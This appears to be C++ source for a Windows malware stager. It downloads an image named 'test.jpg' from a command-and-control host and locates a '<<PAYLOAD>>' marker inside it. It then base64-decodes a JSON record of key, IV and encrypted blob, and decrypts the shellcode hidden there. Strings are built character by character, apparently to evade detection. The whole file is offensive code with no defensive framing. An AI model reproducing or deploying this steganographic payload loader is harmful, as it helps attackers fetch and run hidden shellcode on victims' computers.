#include "Steganography.h"
#include <windows.h>
#include <stdio.h>
#include "crt/Mystring.h"
#include "network/network.h"
#include "Utils/obfuscate.h"
#include "crypto/crypto.h"
#include "Utils/json.h"

ImageInfo GetImage(const wchar_t* C2_HOST, const INTERNET_PORT C2_PORT) {
    ImageInfo image;
    wchar_t path[10];
    path[0] = L'/';
    path[1] = L't';
    path[2] = L'e';
    path[3] = L's';
    path[4] = L't';
    path[5] = L'.';
    path[6] = L'j';
    path[7] = L'p';
    path[8] = L'g';
    path[9] = L'\0';

    MyString response = HttpGet(C2_HOST, path, C2_PORT, true);
    if (response.empty()) {
        return image;
    }

    for (usize i = 0; i < response.size(); ++i) {
        image.ImageBlob.push_back((BYTE)response[i]);
    }

    return image;
}

ImageInfo ExtractShellCode(const Vector<BYTE>& ImageBlob) {
    ImageInfo result;
    if (ImageBlob.empty()) {
        return result;
    }

    char marker[12];
    marker[0]  = '<';
    marker[1]  = '<';
    marker[2]  = 'P';
    marker[3]  = 'A';
    marker[4]  = 'Y';
    marker[5]  = 'L';
    marker[6]  = 'O';
    marker[7]  = 'A';
    marker[8]  = 'D';
    marker[9]  = '>';
    marker[10] = '>';
    marker[11] = '\0';

    size_t markerLen = 11;
    size_t markerPos = 0;
    bool found = false;

    for (size_t i = 0; i < ImageBlob.size() - markerLen; ++i) {
        bool match = true;
        for (size_t j = 0; j < markerLen; ++j) {
            if (ImageBlob[i + j] != (BYTE)marker[j]) {
                match = false;
                break;
            }
        }
        if (match) {
            markerPos = i + markerLen;
            found = true;
            break;
        }
    }

    if (!found) {
        return result;
    }

    while (markerPos < ImageBlob.size()) {
        char c = (char)ImageBlob[markerPos];
        if (c == '\r' || c == '\n' || c == ' ' || c == '\t') {
            markerPos++;
        } else {
            break;
        }
    }

    MyString b64_data;
    for (size_t i = markerPos; i < ImageBlob.size(); ++i) {
        char c = (char)ImageBlob[i];
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '+' || c == '/' || c == '=') {
            char tmp[2] = { c, 0 };
            b64_data.append(tmp);
        } else {
            break;
        }
    }

    if (b64_data.empty()) {
        return result;
    }

    Vector<BYTE> json_bytes = base64_decode(b64_data);
    if (json_bytes.empty()) {
        return result;
    }

    MyString json_str((const char*)&json_bytes[0], json_bytes.size());
    
    Json j = Json::parse(json_str);
    
    MyString key_b64  = j.value("key", "");
    MyString iv_b64   = j.value("iv", "");
    MyString blob_b64 = j.value("blob", "");

    if (key_b64.empty() || iv_b64.empty() || blob_b64.empty()) {
        return result;
    }

    result.shellcode = decryptShellCode(key_b64, iv_b64, blob_b64);
    
    return result;
}